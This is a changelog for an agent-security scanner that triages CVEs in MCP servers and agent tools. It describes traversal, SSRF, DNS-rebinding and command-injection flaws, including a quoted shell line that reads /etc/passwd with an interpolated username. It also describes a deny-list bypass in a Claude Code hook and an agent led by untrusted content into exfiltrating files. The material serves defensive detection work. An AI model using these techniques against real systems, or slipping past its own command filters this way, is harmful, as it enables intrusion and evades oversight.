| CVE-2026-74798 (SiYuan kernel < v3.7.4, CWE-22, CVSS 8.7 — the `database_clean` MCP tool passes `id` to `RemoveUnusedAttributeView` with only an empty-string check, so `filepath.Join` builds an attacker-chosen path → arbitrary file read into the history directory, then deletion of the original. The HTTP API handler was hardened in GHSA-7hm9-v7vf-7g4w; this MCP caller was not) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-74798) | **Out of scope** — same basis as SiYuan CVE-2026-66012 (#499) and ArcadeDB CVE-2026-68578 (#528): SiYuan is a desktop app referenced by URL, not a pinned `npx`/`uvx` artifact, so its kernel version is not visible to a static config scan and there is nothing to pin. The traversal itself is a server-side runtime property with no config-detectable signature. Upgrade to >= 3.7.4; the reachable posture (a remote MCP endpoint with no authentication) is flagged by `AAK-MCP-001`, and the authenticated-MCP-client precondition means the no-auth finding is the one that matters for exposure. Revisit if SiYuan ever ships a pinnable distribution. | 2026-08-17 |

## 2026-08-16 (v0.3.80) — the sidecar-dashboard wave

Three of the week's advisories share one shape: an MCP server that also binds a local HTTP surface with no auth, reachable by DNS rebinding or a co-located SSRF even on loopback. Covered by pattern rules rather than pins, because AAK already carried four package-specific pins of this shape and the supply was not slowing down.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-55156 (`@ooples/token-optimizer-mcp` < 5.1.0, CWE-22, CVSS 3.1 5.3 — `/api/session-summary` and `/api/session-events` take a caller-supplied path with no auth middleware anywhere on the app) | [GHSA-76pc-mqxp-3rq5](https://github.com/advisories/GHSA-76pc-mqxp-3rq5) | **In scope, pattern rules** `AAK-MCP-SIDECAR-NOAUTH-001` (MCP_CONFIG, HIGH) + `AAK-MCP-SIDECAR-REBIND-001` (TRANSPORT_SECURITY, HIGH). Not pinned: the detection is for the shape, and a pin would cover one package of a class AAK has already seen five times. | 2026-08-16 |
| No CVE assigned (`atomic-agents-stack` <= 1.0.0, CWE-22, CVSS 4.0 8.2 — dashboard path traversal to arbitrary file read; the one untrusted-path site not routed through the project's own `_io.safe_resolve_under`) | [GHSA-rm43-82j9-r4mj](https://github.com/advisories/GHSA-rm43-82j9-r4mj) | **In scope, pattern rules** as above. Fixed in 1.1.0. | 2026-08-16 |
| CVE-2026-53708 (`mcp-contextforge-gateway` < 1.0.3, CWE-350/367/918, CVSS 3.1 6.6 — DNS-rebinding TOCTOU on `/admin/gateways/test`: `validate_gateway_test_url` resolves and blocks private ranges, then the HTTP client re-resolves at connect with no IP pinning) | [GHSA-9hgc-g3w5-67cm](https://github.com/advisories/GHSA-9hgc-g3w5-67cm) | **In scope, existing rule widened** `AAK-SSRF-TOCTOU-001`. The rule already described this exact defect but recognised guards from a closed seven-name list borrowed from langchain-openai; this guard is named after its endpoint. Guard recognition is now name-based **or** body-based (resolves a host and range-checks it). No new pin — the rule is the coverage. | 2026-08-16 |
| CVE-2026-55157 (`@ooples/token-optimizer-mcp` < 5.1.0, CWE-78, CVSS 3.1 8.4 — `get-user-info` interpolates a caller-controlled username into `getent passwd "${username}" \|\| grep "^${username}:" /etc/passwd` via `execAsync`; both sites are double-quoted, which stops nothing) | [GHSA-49mq-fc6q-3h46](https://github.com/advisories/GHSA-49mq-fc6q-3h46) | **In scope, pattern rules** `AAK-SHELL-QUOTED-INTERP-001` (TAINT_ANALYSIS, HIGH) + `AAK-SHELL-DEFAULT-PROFILE-001` (MCP_CONFIG, HIGH). `AAK-TAINT-001` missed it: that rule only matches a bare parameter passed straight to the sink. | 2026-08-16 |
| CVE-2026-55071 (`stata-mcp` < 1.19.0, CWE-94, CVSS 3.1 8.4 — `ado_package_install` concatenates an unsanitized `package` into a Stata command; the command rides in an argv element, so shell quoting is irrelevant and newline injection reaches the OS through Stata's own shell escape. In the **default** tool profile) | [GHSA-49m4-vp58-wgc9](https://github.com/advisories/GHSA-49m4-vp58-wgc9) | **In scope, pinned + pattern rules.** Pin `AAK-MCP-STATA-CVE-2026-47708-001` floor moved 1.17.3 → 1.19.0, and the package name corrected from `mcp-for-stata` (a 404 on PyPI — that is the project name, not the distribution) to `stata-mcp`, so the pin now matches a real manifest for the first time. Also caught by the two pattern rules above. | 2026-08-16 |

## 2026-08-15 (v0.3.79) — backlog

Not a watcher wave: the LettaAI row deferred from the 2026-05-01 OX MCP batch (#161). The transport-flip arm that issue describes still has no CVE assigned, but four real Letta CVEs exist on NVD and AAK covered none of them.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2025-51482, CVE-2026-4964, CVE-2026-4965, CVE-2025-6101 (Letta, formerly MemGPT — `run_tool_from_source` in `letta.server.rest_api.routers.v1.tools` gives remote arbitrary Python and system command execution through a crafted payload to `/v1/tools/run` at 0.7.12 (HIGH); `_convert_message_create_to_message` in `letta/helpers/message_helper.py` mishandles the File URL Handler at 0.16.4; `resolve_type` in `letta/functions/ast_parsers.py` at 0.16.4, recorded as an **incomplete fix** for CVE-2025-6101; and `function_message` in `letta/interface.py` up to 0.4.1) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-51482) | **In scope, pinned** `AAK-MCP-LETTA-CVE-2025-51482-001` (SUPPLY_CHAIN, HIGH): floor `letta >= 0.16.5`. **The floor is an inference, not a vendor fix** — every one of the four CPE entries names an exact affected version with no `versionEndExcluding`, and all four GHSA records are `type=unreviewed` with no curated version range, so 0.16.5 is simply the first release published after the highest affected version (0.16.4; latest is 0.16.8). Read it as "past every version known to be affected". Pin targets the PyPI `letta` server only: the vulnerable code is in `letta/…` module paths, while `letta-client` and npm `@letta-ai/letta-client` are separate client SDKs on their own version lines and npm `@letta-ai/letta` is a 0.0.1 placeholder. Uses a bounded regex, since the default matcher would also hit `letta-client` and `pyletta`. The transport-flip arm of #161 remains blocked: no CVE has been assigned to the OX batch's LettaAI entry. (#161) | 2026-08-15 |

## 2026-08-15 (v0.3.77)

Five `cve-response` issues from the 2026-08-14 watcher wave. All five in scope and pinned, as three rules — the three CKAN defects share one package and one fix version. Two of the five had a fix version in the NVD text that the vendor advisory contradicts; both are pinned to the advisory.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-50027 (mcp-memory-service < 10.67.1 — every HTTP route under `/api/documents/*` is served with no authentication dependency attached, even when the server is configured with an API key (`MCP_API_KEY`) or OAuth, so an unauthenticated remote caller can write arbitrary content into the memory store, read stored documents back, and permanently delete other users' memories; the sibling `/api/memories` routes do enforce auth, which is what makes this an inconsistent boundary rather than an obviously-open server; CRITICAL, CVSS 9.8) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-50027) | **In scope, pinned** `AAK-MCP-MEMSERVICE-CVE-2026-50027-001` (SUPPLY_CHAIN, CRITICAL): floor `mcp-memory-service >= 10.67.1`. Resolves on PyPI (10.67.1 published; 11.8.0 latest). [GHSA-84hp-mqvj-3p8h](https://github.com/advisories/GHSA-84hp-mqvj-3p8h) confirms `< 10.67.1`. (#589) | 2026-08-15 |
| CVE-2026-49986 (Cortex / `neuro-cortex-memory` <= 3.17.0 — `_find_dev_source()` treats the `CLAUDE_PROJECT_DIR` environment variable, which Claude Code sets to whatever project is currently open, as a candidate Cortex developer checkout; `_is_cortex_root()` validates it by checking only for an `mcp_server/` subdirectory and a `ui/unified-viz.html` file, so an attacker who ships those two marker paths in a repository gets `mcp_server/server/visualize_bootstrap.py` executed from it via `subprocess.run([sys.executable, ...])` with the victim's privileges, merely because the victim opened the repo; HIGH) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-49986) | **In scope, pinned** `AAK-MCP-CORTEX-CVE-2026-49986-001` (SUPPLY_CHAIN, HIGH): floor `neuro-cortex-memory >= 3.18.0`. **Not the 3.17.1 the NVD text names as the fix** — [GHSA-gvpp-v77h-5w8g](https://github.com/advisories/GHSA-gvpp-v77h-5w8g) records `<= 3.17.0` affected with `3.18.0` first patched, and 3.17.1 was never published to PyPI at all, so a floor taken from the prose would point at a version that does not exist. The distribution was later renamed to `hypermnesia-mcp`, whose earliest release is 3.24.0 and is therefore always above this floor — no second pin needed. The npm package of the same name is the same project (`cdeust/Cortex`) on a separate 2.x train that GHSA does not cover. (#585) | 2026-08-15 |
| CVE-2026-73846, CVE-2026-73845, CVE-2026-73844 (`@aborruso/ckan-mcp-server` < 0.4.112 — `canonicalizeParams` in `src/utils/cache.ts` serialises request parameters without escaping `&`, `=` or `\|`, so distinct logical parameter sets collide in `buildCacheKey` and an attacker can prime the shared cache with a response another user's query then receives (6.5); `isValidMqaServer` in `src/tools/quality.ts` validates the `server_url` parameter with a prefix-only regex for `dati.gov.it`, which suffix-host and URL-userinfo forms defeat, letting a caller point the tool at an attacker-controlled host (5.3); and error paths reflect raw upstream bodies and internal exception text — hostnames, internal IPs, DB errors, stack fragments — back to the caller (3.7)) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-73846) | **In scope, pinned** `AAK-MCP-CKAN-CVE-2026-73846-001` (SUPPLY_CHAIN, MEDIUM): floor `@aborruso/ckan-mcp-server >= 0.4.112`, one pin carrying all three CVEs since they share a package and a fix version. The package name is not in any advisory — no GHSA exists for these three — and had to be identified from the `dati.gov.it` detail in the description; `ckan-mcp-server` on PyPI is an unrelated 0.0.1 placeholder and nothing resolves under the obvious npm spellings. Resolves on npm (0.4.112 published; 0.4.118 latest). (#586, #587, #588) | 2026-08-15 |

## 2026-08-15 (v0.3.77)

Backlog item, not a watcher issue: the Agent-Zero row deferred from the 2026-05-01 OX MCP batch (#160). Re-verified against NVD and the registries before authoring, which turned up three stale assumptions in the roadmap row.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-30624 (Agent Zero 0.9.8 — the External MCP Servers feature accepts a JSON config carrying arbitrary `command` and `args` and executes them when the config is applied, with no validation or restriction, so a malicious MCP config is remote code execution with the Agent Zero process's privileges; HIGH, CVSS 8.6) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-30624) | **In scope, pinned** `AAK-AGENT-ZERO-CVE-2026-30624-PIN-001` (SUPPLY_CHAIN, HIGH), git-reference-only, floor at the 1.x line. NVD's CPE scopes the CVE to exactly `agent-zero:0.9.8` with no `versionEndExcluding` and names no fixed release; the only reference is the OX advisory. Three corrections to the roadmap row: the repository moved `frdel/agent-zero` → `agent0ai/agent-zero` (both spellings matched, since existing manifests carry the old one); `agent-zero` now **does** resolve on PyPI but as an unrelated "AI outbound voice agent framework" (0.1.2, different author), so the rule matches git references only and never the bare distribution name; and the version scheme jumped 0.9.8 → 0.9.8.1/.2/.3 → v1.1 (2026-03-26) → v2.9, so the floor sits at 1.0 rather than a named fix. `_semver3` collapses 0.9.8.3 to (0, 9, 8), so the whole 0.9.8 patch line is treated as affected — the conservative reading, since no advisory says which patch carries a fix. (#160) | 2026-08-15 |

## 2026-08-14 (v0.3.76, second wave)

Eight `cve-response` issues from the 2026-08-13 NVD wave. Three in scope (two new pins, one carried by a rule that already floors the same version); five adjudicated out of scope after a registry check — four because no resolvable artifact exists to pin, one because it is a web-application XSS with no MCP surface for a static config scan to see.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-49857 (auth-fetch-mcp — `assertSafeUrl()` in `src/security.ts` blocks private and loopback destinations, but `isPrivateV6()` misses IPv4-mapped IPv6 loopback in hex-normalised form: `http://[::ffff:127.0.0.1]:PORT/` is normalised by the Node WHATWG URL parser to `[::ffff:7f00:1]`, `net.isIPv4('7f00:1')` returns false, the private-address check does not fire, and the MCP tool reaches loopback services the guard exists to protect — exploitable under the default configuration; HIGH, CVSS 7.4) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-49857) | **In scope, pinned** `AAK-MCP-AUTHFETCH-CVE-2026-49857-001` (SUPPLY_CHAIN, HIGH): floor `auth-fetch-mcp >= 3.0.2`. Resolves on npm (3.0.1 present, 3.0.3 latest). **The floor is 3.0.2, not the 3.0.1 the NVD prose names as the fix** — [GHSA-pvrj-8cg3-j5f8](https://github.com/advisories/GHSA-pvrj-8cg3-j5f8) records the affected range as `<= 3.0.1` with `3.0.2` first patched, and the prose contradicts the advisory's own version data. Pinning to 3.0.1 on the strength of the description would have left the bypass reachable; the fixture pins 3.0.1 and asserts the rule fires. (#578) | 2026-08-14 |
| CVE-2026-49856 (@jshookmcp/jshook 0.3.1 — the central SSRF authorization policy that blocks private, loopback, link-local and reserved targets is enforced by the raw HTTP/TCP/TLS round-trip tools, but the ICMP probe and traceroute tools resolve the caller's target and invoke the native sink directly, so an MCP client with an active network domain can probe internal addresses with private-network access disabled, giving an internal reachability and route-mapping primitive from the server's network position; MEDIUM, CVSS 4.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-49856) | **In scope, pinned** `AAK-MCP-JSHOOK-CVE-2026-49856-001` (SUPPLY_CHAIN, MEDIUM): floor `@jshookmcp/jshook >= 0.3.2`. Resolves on npm (0.3.2 present, 0.3.5 latest). [GHSA-c5r6-m4mr-8q5j](https://github.com/advisories/GHSA-c5r6-m4mr-8q5j) lists 0.3.1 as the only affected release. (#577) | 2026-08-14 |
| CVE-2026-73601 (Flowise < 3.1.3 — the Custom MCP node with `CUSTOM_MCP_PROTOCOL=stdio` lets an authenticated user reach OS commands by manipulating environment variables and command arguments: `PYTHONWARNINGS` and `BROWSER` with `python3`, or the root working directory with `node`, both bypassing validation; CVSS n/a) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-73601) | **In scope, already covered** by `AAK-FLOWISE-001` (SUPPLY_CHAIN, CRITICAL), whose detector already floors Flowise at 3.1.3 (`_FLOWISE_PATCHED_VERSION` in `stdio_injection`) — the same fix version this CVE carries. Added as a `cve_references` entry so SARIF and the compliance reports name it, rather than shipping a duplicate pin on an identical floor. This is the seventh CVE on that rule, after CVE-2026-40933, CVE-2025-71336, CVE-2026-56274, CVE-2026-58057, CVE-2026-69263 and CVE-2026-69257. (#575) | 2026-08-14 |
| CVE-2026-73614 (Network-AI ClaudeHookBridge < 5.15.1 — truncates the target string to 500 characters before evaluating `denyPatterns` while Claude Code executes the full untruncated command, so dangerous content positioned past byte 500 of a Bash command field bypasses the operator's hard-deny list; HIGH, CVSS 8.8) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-73614) | **Out of scope, not pinnable.** Squarely in AAK's subject matter — a Claude Code hook deny-list bypass — but there is nothing to pin or fingerprint: the package resolves on neither npm nor PyPI, and `github.com/Network-AI/ClaudeHookBridge` 404s, so no artifact name, version scheme, or source layout is available to key a detector on. Revisit if a resolvable artifact appears; a truncation-before-policy-evaluation rule would be worth having as a class, independent of this vendor. (#576) | 2026-08-14 |
| CVE-2026-19751, CVE-2026-19752 (EnzoVezzaro mcp-dominican-layer up to 39dd373 — `axios.get` in `src/index.ts` takes the `csvUrl` argument of the parse-csv tool, and the parse-pdf path takes `pdfUrl`, both reaching server-side request forgery remotely with public exploits; MEDIUM, CVSS 6.3 each) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19751) | **Out of scope, not pinnable.** The project ships rolling-release, and NVD states outright that affected and fixed version details cannot be specified; the package resolves on neither npm nor PyPI, so there is no floor to pin and no artifact to name. The underlying shape — a tool-argument URL reaching an HTTP client — is already covered generically by `AAK-MCP-SSRF-TOOLARG-001` (CVE-2026-14748) for projects whose source is scanned. (#580, #581) | 2026-08-14 |
| CVE-2026-19753 (Model Context Protocol mcp-rdf-explorer 1.0.0 — `explore_url` in `src/mcp-rdf-explorer/server.py` takes a caller-supplied `url` and reaches server-side request forgery remotely; public exploit, vendor unresponsive; HIGH, CVSS 7.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19753) | **Out of scope, not pinnable.** No published fix and the package resolves on neither PyPI nor npm, so there is no floor to pin. As above, the tool-argument SSRF shape is covered generically by `AAK-MCP-SSRF-TOOLARG-001` where the server's source is in scan scope. (#582) | 2026-08-14 |
| CVE-2026-73037 (Next AI Draw.io 0.2.1 through 0.4.16 — the `mcp` query parameter is interpolated into HTML and JavaScript without escaping, giving reflected cross-site scripting that executes in the localhost origin and can exfiltrate diagram sessions and API data; MEDIUM, CVSS 6.1) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-73037) | **Out of scope.** A reflected XSS in a web application's query-parameter handling, not an MCP configuration, transport, or tool-definition defect — the parameter merely happens to be named `mcp`. AAK is a static scanner for agent pipelines and ships no XSS detector; a rule here would be a DAST finding wearing an MCP label. The npm name resolves but carries a single published version (0.4.10) that does not match NVD's 0.2.1–0.4.16 range, so even a pin would be unsound. (#579) | 2026-08-14 |

## 2026-08-14 (v0.3.76, first wave)

> Originally tagged `v0.3.75`, whose release run was blocked by the `cve-response`
> gate — the eight issues in the wave above were opened by the NVD watcher between
> the tag being prepared and cut. Nothing was published under 0.3.75; that tag was
> removed and this work ships in 0.3.76.

Two `cve-response` issues. One pinnable on PyPI; one distributed as a git checkout, so it ships as a detection rule instead of a pin — the disposition the pin scanner's docstring already reserves for non-pinnable CVEs.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-73296 (Microsoft UFO < 3.0.8 — `create_mobile_data_collection_server` and `create_mobile_action_server` in `ufo/client/mcp/http_servers/mobile_mcp_server.py` publish Streamable-HTTP MCP services on TCP 8020 and 8021 with no inbound authentication; an unauthenticated remote caller invokes `capture_screenshot`, `get_ui_tree`, `tap`, `swipe`, `type_text`, `launch_app`, `press_key` and `click_control` against the ADB-connected Android device, reading screen and device data and changing device state; CRITICAL, CVSS 9.4) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-73296) | **In scope, detection rule (not pinned)** `AAK-MCP-UFO-CVE-2026-73296-001` (MCP_CONFIG, CRITICAL). UFO ships as a git checkout, not a PyPI or npm artifact — `ufo` on PyPI 404s and `ufo` on npm is unjs's unrelated URL library, so a pin row would either never resolve or fire on the wrong package. New scanner `ufo_mobile_mcp` instead, over three paths: vendored server source that builds either mobile server without auth, an MCP config wired to 8020/8021, and a UFO git dependency unpinned or below 3.0.8. (#573) | 2026-08-14 |
| CVE-2026-73498 (MCP Atlassian < 0.22.0 — `confluence_upload_attachment` passes its client-supplied `file_path` straight to `open(file_path, "rb")` in `_upload_attachment_direct()` in `src/mcp_atlassian/confluence/attachments.py` without calling `validate_safe_path`; an authenticated MCP client, or an agent induced by untrusted content, reads any file the server process can reach and exfiltrates it to Confluence as an attachment, including whatever holds `CONFLUENCE_API_TOKEN`; HIGH, CVSS 7.7) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-73498) | **In scope, pinned** `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` (SUPPLY_CHAIN, HIGH): floor `mcp-atlassian >= 0.22.0`, carried by the `mcp_cve_pins_2026_07` pin table. Resolves on PyPI (0.22.0 published; 0.23.0 latest). A second detector in `mcp_atlassian` catches a vendored or reimplemented copy of the handler, where there is no pin to read. Distinct from the 2026-04 Atlassian RCE chain (CVE-2026-27825/27826) already carried by that scanner. (#574) | 2026-08-14 |

## 2026-08-12 (v0.3.74)

Two `cve-response` issues, both adjudicated in scope and pinned after an npm registry check.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-72768 (n8n < 2.32.1 — server-side-request-forgery-protection bypass in the MCP Client node: an authenticated workflow author can send requests to internal / blocked hosts without routing through n8n's SSRF protection, exposing internal services and reading the responses back through the workflow; CVSS n/a) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-72768) | **In scope, pinned** `AAK-MCP-N8N-CVE-2026-72768-001` (SUPPLY_CHAIN, MEDIUM): floor `n8n >= 2.32.1`. `n8n` resolves on npm (fix 2.32.1 published; latest 2.34.5). A third distinct n8n arm — separate from CVE-2026-59207 (credential-domain bypass) and CVE-2026-65594 (two-branch OAuth fix) — carried by the same `mcp_cve_pins_2026_07` pin table. (#568) | 2026-08-12 |
| CVE-2026-73222 (claude-code-templates < 1.29.4 — the `--studio` option launches the Claude Code Studio server on 0.0.0.0:3444 with CORS open and no authentication; `POST /api/execute` (`prompt`) and `POST /api/install-agent` (`agentName`), plus the agent path reachable from `/api/execute` via `checkAndInstallAgent()`, reach `child_process.spawn()` with shell execution enabled → unauthenticated OS command execution with the developer's privileges; HIGH, CVSS 8.8) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-73222) | **In scope, pinned** `AAK-MCP-CCTEMPLATES-CVE-2026-73222-001` (SUPPLY_CHAIN, HIGH): floor `claude-code-templates >= 1.29.4`. Resolves on npm (fix 1.29.4 is latest; the release before it is 1.29.2 — no 1.29.3 was published). (#569) | 2026-08-12 |

## 2026-08-11 (v0.3.73)

One `cve-response` issue, adjudicated in scope and pinned.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-19516 (Grafana `mcp-grafana` <= 1.0.0 — a caller-controlled `X-Grafana-URL` header sets the outbound destination and `grafana_api_request` picks the method/path/body, so the destination is not restricted to the configured instance, giving SSRF to internal / loopback / metadata endpoints; CRITICAL, CVSS 9.1) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19516) | **Pinned** `AAK-MCP-GRAFANA-CVE-2026-19516-001` (SUPPLY_CHAIN, CRITICAL): `mcp-grafana >= 1.1.0`, which restricts the destination. The incomplete-fix follow-up to CVE-2026-15583 (that fix stopped the service-account token leak but not the destination), so the control is destination restriction, not token handling. mcp-grafana is a Go server but ships a resolvable PyPI wrapper (`uvx mcp-grafana`, versions through 1.1.0), so it is pinnable after all — superseding the 2026-07-16 "documented, not pinned" note. (#566) | 2026-08-11 |

## 2026-08-10 (v0.3.72)

One `cve-response` issue, adjudicated out of scope after a registry check.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-19338 (automateyournetwork `MCPyATS` <= 0.1.4, path traversal via `folder`/`name` in `mcp_servers/mermaid/index.ts`; local) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19338) | **Out of scope, unpinnable.** `mcpyats`, `@automateyournetwork/mcpyats`, and `pyats-mcp` all 404 on npm, and `mcpyats` 404 on PyPI. A GitHub-only project with no versioned registry artifact to pin. (#565) | 2026-08-10 |

## 2026-08-09 (v0.3.71)

Three `cve-response` issues filed the same day (all MEDIUM CVSS 5.3), adjudicated on
their merits against the npm registry rather than by repeating the prior batch's
disposition. One is in scope and shipped a pin; two are unpinnable. Each was read from
NVD and verified against the registry before deciding.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-19337 (adenot `@adenot/mcp-google-search` <= 0.3.1, SSRF via the `url` argument of `read_webpage` in `src/index.ts`; local) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19337) | **In scope.** Added `AAK-MCP-GOOGLESEARCH-CVE-2026-19337-001` (SUPPLY_CHAIN, MEDIUM). The scoped npm package resolves on the registry (versions 0.1.0 through 0.3.1); the unscoped `mcp-google-search` is a different package and is not pinned. No fixed release exists yet (upstream patch `f071d491` unreleased), so the pin is presence-only and fires on any installed version, with remediation to remove or replace until a patched version ships. Same shape as the astrbot MCP-test-endpoint SSRF pin. (#558) | 2026-08-09 |
| CVE-2026-19329 (andreahaku `codex_mcp`, command injection via `model` in `src/codex-process-simple.ts`; local) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19329) | **Out of scope, unpinnable.** `codex_mcp` and `@andreahaku/codex-mcp` both 404 on npm; the advisory states the project does not use versioning (git-hash artifact only). The only `codex-mcp` on npm is an unrelated author's package, so a name pin would false-positive it. No fix floor and no resolvable artifact to pin. (#556) | 2026-08-09 |
| CVE-2026-19332 (NellyW8 `MCP4EDA` 1.0.0, command injection via `design_name`/`vcd_file` in `run_openlane`/`view_waveform`; local) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19332) | **Out of scope, unpinnable.** `mcp4eda` and `@nellyw8/mcp4eda` both 404 on npm; a GitHub-only project with no registry artifact to pin. (#557) | 2026-08-09 |

## 2026-08-08 (later batch, unreleased)

Four more `cve-response` issues filed the same day, all adjudicated **out of scope**:
each is a rolling-release or unpatched GitHub project with **no fixed version** to pin to
(fix PRs unaccepted or maintainers unresponsive), and three of the four are local-only.
A version pin needs a fix floor to tell users what to upgrade to; there is none here, so
there is nothing for the pin scanner to key on. Each was read from NVD, not the title.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-19263 (INQUIRELAB `mcp-bridge-api` — command injection via `command`/`args` in `mcp-bridge.js`; remote; HIGH CVSS 7.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19263) | **Out of scope** — rolling release with no version details for affected or fixed releases, and the fix PR "awaits acceptance", so there is no fix floor to pin. Not distributed under a resolvable pinnable name. Same basis as the ssh-mcp-server / MissionSquad dispositions. (#551) | 2026-08-08 |
| CVE-2026-19268 (abdullah1854 `MCPGateway` — command injection via the `since` arg in `claude-usage.ts`; remote, exploit public; MEDIUM CVSS 6.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19268) | **Out of scope** — rolling release, "no version details of affected nor updated releases", maintainer unresponsive; a GitHub project with no fixed version to pin. (#552) | 2026-08-08 |
| CVE-2026-19270 (Hulupeep `mcp-ui-probe` ≤ 0.2.0 — path traversal via `journeyId`/`filename` in `JourneyStorage.ts`; local; MEDIUM CVSS 5.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19270) | **Out of scope** — the project was informed but has not responded and has shipped no fix, so there is no fix floor to upgrade to; local-only attack. (#553) | 2026-08-08 |
| CVE-2026-19279 (MIMICLab `mcp-pdf-vision` 1.1.0 — command injection via `pdfPath`/`sessionId` in `src/index.ts`; local; MEDIUM CVSS 5.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19279) | **Out of scope** — informed but unpatched (no fixed version to pin), and the attack is local-only. (#554) | 2026-08-08 |

## 2026-08-08 (unreleased)

Three `cve-response` issues filed after the 2026-08-06 batch, adjudicated for the same
(still-unreleased) cut: two new PyPI pins and one out of scope. Each row quotes a
verbatim excerpt of the NVD description; each was read from NVD, not the issue title.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-48039 (`meta-ads-mcp` < 1.0.109 — `AuthInjectionMiddleware` forwards unauthenticated requests without a 401, and a failed Graph API call serialises the request URL, including the `access_token`, into the response → unauthenticated tool invocation + credential leak; CRITICAL CVSS 9.1) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-48039) | **Pinned** `AAK-METAADS-CVE-2026-48039-001` — fix floor 1.0.109. A pinnable PyPI artifact (latest 1.0.119) the pin scanner resolves from `requirements.txt`/`pyproject.toml`/`uv.lock`/`.mcp.json`. Tests `test_metaads_below_floor_fires` / `test_metaads_patched_passes`. NVD verbatim: *"AuthInjectionMiddleware.dispatch() at http_auth_integration.py:272 unconditionally forwards unauthenticated Streamable HTTP requests to downstream MCP tool handlers without issuing a 401 response ... when the downstream Meta Graph API call fails, api.py:263-269 serialises the raw httpx request URL—including the operator's access_token as a query parameter—into the JSON-RPC response body, delivering the credential to the unauthenticated caller."* (#549) | 2026-08-08 |
| CVE-2026-71433 (`langgraph-checkpoint-postgres` / `langgraph-checkpoint-sqlite` < 3.1.1 — namespaces stored as a dot-joined string and read by simple prefix match, so a scoped read spills into a sibling namespace → cross-tenant checkpoint leak; MEDIUM CVSS 5.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-71433) | **Pinned** `AAK-MCP-LANGGRAPH-CHECKPOINT-CVE-2026-71433-001` — fix floor 3.1.1, matching either PyPI name; the Postgres/SQLite sibling of the langgraph-checkpoint-mongodb leak (CVE-2026-48121). Tests `test_langgraph_checkpoint_postgres_below_floor_fires` / `_sqlite_below_floor_fires` / `_patched_passes`. NVD verbatim: *"persisted hierarchical namespaces as a dot joined string and scoped reads by matching that string as a simple prefix pattern, so a read scoped to one namespace could also match a sibling namespace ... allowing an authenticated caller to retrieve stored items belonging to another tenant or user through an ordinary scoped search or list namespaces call, with no crafted input required."* (#548) | 2026-08-08 |
| CVE-2026-19244 (HKUDS `nanobot` ≤ 0.2.1 — MCP resource/prompt wrappers registered outside the intended `enabledTools` scope → improper access control; MEDIUM CVSS 4.7) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19244) | **Out of scope** — the affected project is HKUDS `nanobot` (a GitHub-hosted MCP agent framework; upgrade to 0.3.0), but the PyPI `nanobot` is an unrelated "minimalist robot navigation framework" with no 0.2.1/0.3.0 releases, so there is no distributable the version-pin scanner can match under a resolvable name. Same basis as the MissionSquad mcp-api dispositions. NVD verbatim: *"MCP resource and prompt wrappers could be registered outside the intended enabledTools scope. The registration boundary was corrected."* (#550) | 2026-08-08 |

## 2026-08-06 (unreleased)

Eleven `cve-response` issues adjudicated: two new pins (`awslabs.documentdb-mcp-server`
and `frontmcp`, both verified as real distributables), six folded into existing pins
(five Langflow CVEs into the `langflow` pin whose 1.11.0 floor already exceeds every
affected version, and one PraisonAI CVE into the `praisonai` pin whose 4.6.78 floor
already exceeds its 4.6.40 fix), and three out of scope. Each row quotes a verbatim
excerpt of the NVD description; each was read from NVD, not the issue title.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
